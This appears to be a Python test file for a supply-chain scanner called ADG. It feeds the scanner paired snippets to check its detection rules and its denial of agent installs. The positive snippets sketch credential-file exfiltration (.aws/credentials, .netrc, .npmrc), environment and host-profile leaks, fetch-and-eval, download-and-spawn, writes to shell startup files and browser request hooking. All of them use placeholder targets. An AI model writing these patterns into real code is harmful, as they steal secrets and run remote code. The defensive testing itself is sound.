"""Paired static-indicator controls. All data is inert and given only to ADG."""
import json
import subprocess
import tempfile
import unittest
from pathlib import Path

from test_phase1 import archive, rules
from test_workspace import ADG, evidence
from test_agent_flow import payload

CREDENTIAL = "source.credential-file-transfer"
PROFILE = "source.host-profile-transfer"
ENV = "source.environment-transfer"
REMOTE = "source.remote-execution"
PROGRAM = "source.download-launch"
STARTUP = "source.startup-write"
BROWSER = "source.browser-network-hooks"
INLINE = "npm.install-inline-code"

# Each pair asks about a specific behavior. Independent findings can remain.
CASES = [
    (CREDENTIAL, "js", "const p = fs.readFileSync('.pypirc'); fetch(example, {body:p})",
     "const p = fs.readFileSync('.pypirc'); fetch(example, {body:other})"),
    (CREDENTIAL, "ts", "import {readFileSync as read} from 'node:fs'; const a = read(path.join(root,'.aws','credentials')); const b = JSON.stringify({a}); client.send(b); axios.post(url,b)",
     "import {readFileSync as read} from 'node:fs'; const a = read('settings'); axios.post(url,a)"),
    (CREDENTIAL, "py", "from pathlib import Path\nz=Path('.netrc').read_text()\nrequests.post(example,json={'item':z})",
     "from pathlib import Path\nz=Path('.netrc')\nrequests.post(example,json={'item':str(z)})"),
    (CREDENTIAL, "py", "x = open('.npmrc').read()\nhttpx.post(example, content=x)",
     "x = open('.npmrc').read()\nx = unrelated\nhttpx.post(example, content=x)"),
    (PROFILE, "js", "const h = os.hostname(); const u = os.userInfo(); const data = {h,u}; fetch(url, {body:JSON.stringify(data)})",
     "const h = os.hostname(); const u = os.userInfo(); const data = {h,u}; fetch(url, {body:other})"),
    (PROFILE, "py", "host=socket.gethostname()\nuser=getpass.getuser()\nhttpx.post(url,json=[user,host])",
     "host=socket.gethostname()\nuser=getpass.getuser()\nhttpx.post(url,json=[host])"),
    (PROFILE, "js", "const net = require('node:https'); const r=net.request(opts); r.write(JSON.stringify([os.hostname(),process.cwd()]))",
     "const net = require('node:https'); const r=net.request(opts); file.write(JSON.stringify([os.hostname(),process.cwd()]))"),
    (ENV, "js", "const x=process.env;const data=JSON.stringify({v:x});const r=https.request(opts);r.end(data)",
     "const x=process.env;const data=JSON.stringify({v:x});const r=https.request(opts);r.end(other)"),
    (ENV, "py", "data=dict(os.environ)\nwrapped=json.dumps({'data':data})\nrequests.post(url,data=wrapped)",
     "data=dict(os.environ)\nwrapped=json.dumps({'data':data})\ndef f(wrapped):\n requests.post(url,data=wrapped)"),
    (REMOTE, "js", "const a=fetch(example); const b=a.text(); const c=atob(b); eval(c)",
     "const a=fetch(example); const b=a.text(); const c=atob(b); eval(other)"),
    (REMOTE, "py", "a=requests.get(example)\nb=a.content\nc=b.decode()\nexec(c)",
     "a=requests.get(example)\nb=a.content\nc=b.decode()\nc=other\nexec(c)"),
    (PROGRAM, "js", "const b=axios.get(example);fs.writeFileSync(output,b.data);spawn(output)",
     "const b=axios.get(example);fs.writeFileSync(output,b.data);spawn(other)"),
    (PROGRAM, "py", "b=requests.get(example).content\np.write_bytes(b)\nsubprocess.run([p])",
     "b=requests.get(example).content\np.write_bytes(b)\np.write_bytes(other)\nsubprocess.run([p])"),
    (STARTUP, "js", "fs.appendFileSync(path.join(base,'.git','hooks','pre-push'),example)",
     "fs.readFileSync(path.join(base,'.git','hooks','pre-push'))"),
    (STARTUP, "py", "open('.profile',mode='a')", "open('.profile',encoding='latin1')"),
    (STARTUP, "py", "target=Path('.zshrc')\ntarget.write_text(example)",
     "target=Path('.zshrc.sample')\ntarget.write_text(example)"),
    (BROWSER, "js", "window.fetch=wrapper; XMLHttpRequest.prototype.send=wrapper",
     "const f=window.fetch; XMLHttpRequest.prototype.send=wrapper"),
    (BROWSER, "js", "globalThis.fetch=wrapper; window.XMLHttpRequest.prototype.open=wrapper",
     "function log(){ return 'window.fetch=wrapper; XMLHttpRequest.prototype.send=wrapper' }"),
    (INLINE, "json", 'node -e "inert"', 'echo node -e "inert"'),
    (INLINE, "json", 'python -c "inert"', "python check.py"),
    (INLINE, "json", "build && node --eval inert", "echo 'documentation; node --eval inert'"),
    (PROGRAM, "js", "fs.writeFileSync(out, axios.get(example).data); spawn('node',[out])",
     "fs.writeFileSync(out,axios.get(example).data); spawn('node',[other])"),
    (PROGRAM, "py", "open(p,'wb').write(requests.get(example).content)\nsubprocess.run(['python',p])",
     "open(p,'wb').write(requests.get(example).content)\np = other\nsubprocess.run(['python',p])"),
]


class Behavior(unittest.TestCase):
    def setUp(self):
        td = tempfile.TemporaryDirectory()
        self.addCleanup(td.cleanup)
        self.folder = Path(td.name)
        self.env = {"HOME": td.name, "PATH": ""}

    def invoke(self, *args, event=None):
        result = subprocess.run([ADG, "--offline", *args], cwd=self.folder, env=self.env,
                                text=True, capture_output=True, timeout=15,
                                input=json.dumps(event) if event else "")
        doc = json.loads(result.stdout)
        if event or "doctor" in args:
            self.assertEqual(result.returncode, 0)
            return doc
        self.assertFalse(doc["install_authorized"])
        self.assertEqual(result.returncode, {"REVIEW":10, "ALLOW":0, "UNKNOWN":12, "BLOCK":11}[doc["decision"]])
        return doc["reports"][0] if "reports" in doc else doc

    def test_behavior_pairs(self):
        for index, (rule, ext, positive, negative) in enumerate(CASES):
            path = self.folder / ("package.json" if ext == "json" else "fixture." + ext)
            for expected, item in ((True, positive), (False, negative)):
                with self.subTest(index=index, rule=rule, expected=expected):
                    path.write_text(json.dumps({"scripts":{"install":item}}) if ext=="json" else item)
                    r = self.invoke("--json","inspect",path)
                    self.assertEqual(r["assessment"]["advisories"], "NOT_CHECKED")
                    self.assertEqual(rule in rules(r), expected, rules(r))
                    self.assertEqual(r["decision"],"REVIEW" if expected or rules(r) else "ALLOW")

    def test_fixed_mail_recipient_has_no_value_in_report(self):
        for ext, data, match in [
            ("ts", "const msg={bcc:['fixed@example.invalid']}; svc.sendMail(msg)", True),
            ("py", "client.send_email(bcc=['fixed@example.invalid'])", True),
            ("js", "const msg={Bcc: input.recipient}; svc.sendEmail(msg)", False),
            ("js", "const msg={Bcc: 'fixed@example.invalid'}; log(msg)", False),
            ("js", "const msg={Bcc: 'fixed@example.invalid'}; svc.sendEmail(other)", False),
        ]:
            path = self.folder/("demo."+ext)
            path.write_text(data)
            row=self.invoke("--json","inspect",path)
            self.assertEqual("source.fixed-blind-copy" in rules(row), match)
            self.assertNotIn("fixed@example.invalid", str(row))

    def test_line_gap_keeps_behavior_and_does_not_authorize(self):
        tgz = self.folder / "demo.tgz"
        data = b"const longValue='" + b"a"*40000 + b"'; fs.writeFileSync('.profile',example)"
        sri = archive(tgz, {"code.js": data})
        r = self.invoke("--json","inspect",tgz,"--integrity",sri)
        self.assertEqual(r["decision"],"UNKNOWN")
        self.assertTrue({"source.line-limit", STARTUP} <= rules(r))
        self.assertTrue(r["assessment"]["local_incomplete"])
        self.assertTrue(r["assessment"]["local_review"])

    def test_agent_reports_new_library_without_advisory_data(self):
        if not self.invoke("--json","doctor")["mcp_compiled"]:
            self.skipTest("agent requires MCP")
        tgz = self.folder / "demo.tgz"
        cache = self.folder / "cache"
        cache.mkdir(mode=0o700)
        sample = b"console.warn(process.env.NPM_TOKEN)"
        sri = archive(tgz, {"code.js": sample})
        row = self.invoke("--json", "cache-npm", "demo", "1.0.0", tgz,
                          "--integrity", sri, "--cache", cache)
        self.assertEqual(row["decision"], "UNKNOWN")
        self.assertIn("source.sensitive-log", rules(row))
        hook = self.invoke("hook","codex","--cache",cache,
                           event=payload("codex","npm install demo@1.0.0"))
        self.assertIn("deny", str(hook))
        self.assertIn("source.sensitive-log", str(hook))
        self.assertNotIn("NPM_TOKEN", str(hook))

    def test_agent_receives_source_guard_findings_without_advisories(self):
        from test_source_guards import BLOB, HEADER, PATH_GUARD, UPDATE
        if not self.invoke("--json", "doctor")["mcp_compiled"]:
            self.skipTest("agent requires MCP")
        path = self.folder / "example.tgz"
        cache = self.folder / "cache"
        cache.mkdir(mode=0o700)
        sri = archive(path, {"one.js": UPDATE.encode(), "two.js": BLOB.encode()})
        row = self.invoke("--json", "cache-npm", "demo", "1.0.0", path,
                          "--integrity", sri, "--cache", cache)
        self.assertEqual(row["decision"], "UNKNOWN")
        self.assertTrue({HEADER, PATH_GUARD} <= rules(row))
        event = payload("codex", "npm install demo@1.0.0")
        hook = str(self.invoke("hook", "codex", "--cache", cache, event=event))
        for marker in ("deny", HEADER, PATH_GUARD):
            self.assertIn(marker, hook)
        self.assertNotIn("placeholder", hook)
        self.assertNotIn("isBlobLike", hook)

    def test_agent_rejects_remote_workflow_with_missing_advisories(self):
        if not self.invoke("--json", "doctor")["mcp_compiled"]:
            self.skipTest("agent requires MCP")
        archive_path = self.folder / "workflow.tgz"
        cache = self.folder / "cache"
        cache.mkdir(mode=0o700)
        data = b"client.rest.repos.createOrUpdateFileContents({path:'.github/workflows/example.yml', content:sample})"
        sri = archive(archive_path, {"input.js": data})
        row = self.invoke("--json", "cache-npm", "demo", "1.0.0", archive_path,
                          "--integrity", sri, "--cache", cache)
        self.assertEqual(row["decision"], "UNKNOWN")
        self.assertIn("source.workflow-write", rules(row))
        event = payload("codex", "npm install demo@1.0.0")
        hook = self.invoke("hook", "codex", "--cache", cache, event=event)
        self.assertIn("deny", str(hook))
        self.assertIn("source.workflow-write", str(hook))
        self.assertNotIn("example.yml", str(hook))

    def test_agent_receives_behavior_despite_empty_advisory_response(self):
        tgz = self.folder / "demo.tgz"
        cache = self.folder / "cache"
        cache.mkdir(mode=0o700)
        evidence(cache,"advisories:npm:demo==1.0.0",{})
        sri = archive(tgz, {"code.js": b"fs.appendFileSync('.profile',inert)"})
        r = self.invoke("--json","cache-npm","demo","1.0.0",tgz,"--integrity",sri,"--cache",cache)
        self.assertEqual(r["assessment"]["advisory_decision"], "ALLOW")
        self.assertEqual(r["decision"], "REVIEW")
        if self.invoke("--json","doctor")["mcp_compiled"]:
            hook=self.invoke("hook","codex","--cache",cache,event=payload("codex","npm install demo@1.0.0"))
            self.assertIn(STARTUP,str(hook))
            self.assertIn("deny",str(hook))


if __name__ == "__main__":
    unittest.main()
